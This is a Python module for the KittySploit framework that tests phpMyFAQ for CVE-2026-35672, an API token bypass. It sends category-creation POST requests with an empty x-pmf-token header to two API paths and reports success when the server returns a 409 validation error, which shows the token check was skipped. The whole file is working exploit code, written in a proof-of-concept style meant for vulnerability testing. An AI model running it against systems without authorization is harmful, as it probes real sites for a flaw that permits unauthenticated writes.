#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-35672 — phpMyFAQ REST write with empty x-pmf-token."""

from __future__ import annotations

import json
import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "phpMyFAQ CVE-2026-35672 API token bypass",
        "description": (
            "Posts to category API with empty x-pmf-token header. "
            "409 validation proves token check was bypassed (no category created)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-35672"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-35672"],
        "tags": ["phpmyfaq", "auth-bypass", "cve-2026-35672", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["vuln_proof"],
            "chain": {
                "suggested_followups": ["scanner/http/phpmyfaq_cve_2026_35672_detect"],
            },
        },
    }

    def run(self):
        label = f"kitty{secrets.token_hex(3)}"
        body = {
            "language": "en",
            "parent-id": 0,
            "parent-category-name": label,
            "category-name": label,
            "description": label,
            "is-active": False,
            "show-on-homepage": False,
        }
        headers = {"Content-Type": "application/json", "x-pmf-token": ""}
        for path in ("/api/v3.1/category", "/api/v3.0/category"):
            r = self.http_request(
                "POST",
                path,
                headers=headers,
                data=json.dumps(body),
                allow_redirects=False,
            )
            if not r:
                continue
            if int(r.status_code or 0) == 409:
                text = r.text or ""
                if '"stored":false' in text and "parent category name was not found" in text:
                    print_success(f"phpMyFAQ accepted empty API token ({path})")
                    self.set_info(severity="high", cve="CVE-2026-35672", path=path)
                    return True
        print_error("Token bypass not observed")
        return False